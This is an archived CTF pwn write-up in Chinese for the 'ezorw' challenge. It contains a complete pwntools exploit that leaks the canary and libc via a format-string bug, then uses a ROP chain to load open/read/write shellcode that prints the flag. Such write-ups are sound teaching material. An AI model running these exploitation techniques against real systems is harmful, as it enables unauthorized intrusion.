---
title: newstar2023 week3 - orw rop
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2023/10/11/W3_orw_rop
published_at: '2023-10-11'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- CTF
- pwn
- noob
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:cd6a74fae564dabb605465748941b7bc39e37eb2ded22a362e3434acad27d139
---

> **原文标题**：newstar2023 week3 - orw rop
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2023/10/11/W3_orw_rop>
> **发布日期**：2023-10-11 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件分析

下载`ezorw`, NX on, PIE off, Canary on, RELRO partial
ghidra分析为64位程序

## 解题思路

程序存在一片区域rwx，并且禁用了system，那么只要将shellcode写到那片区域，
再执行就可以了

那么没有gadgets怎么办？libc里应有尽有，只要知道了libcBase就可以拿到

## EXPLOIT

```iseeu
from pwn import *
context.arch = 'amd64'
sh = remote('node4.buuoj.cn', 28119)

# payload 1
sh.sendline(b'%11$p') # get canary
sh.recvline(b'x\n') # skip
canary = int(sh.recvline()[:18], 16)

elf = ELF('ezorw')
putsGot = elf.got['puts']
main = elf.symbols['main']

# payload 2, notice seccomp requires a balanced stack; place putsGot on stack
retAddr = 0x4013b2
sh.sendline(b'0'*0x28 + p64(canary) + b'0'*8 + p64(retAddr) + p64(main) + p64(putsGot))

# payload 3, get puts@got
sh.sendlineafter(b'x\n', b'%13$s')
putsGotAddr = u64(sh.recvline()[:6] + b'\0\0')

libcBase = putsGotAddr - 0x80ed0
popRsi = libcBase + 0x2be51
popRdxRbx = libcBase + 0x90529 # some gadgets in libc
readPlt = elf.plt['read']

# payload 4, make a read call to read shellcode to 0x66660000
sh.sendlineafter(b'now', b'0'*0x28 + p64(canary) + b'0'*8 + p64(popRsi) + p64(0x66660000) + p64(popRdxRbx) + p64(0x100) + p64(0) + p64(readPlt) + p64(0x66660000))

# payload 5, create orw shellcode
shc = asm(shellcraft.open('./flag') + shellcraft.read('rax', 'rsp', 0x100) + shellcraft.write(1, 'rsp', 0x100))
sh.sendline(shc)

sh.interactive()
```

Done.
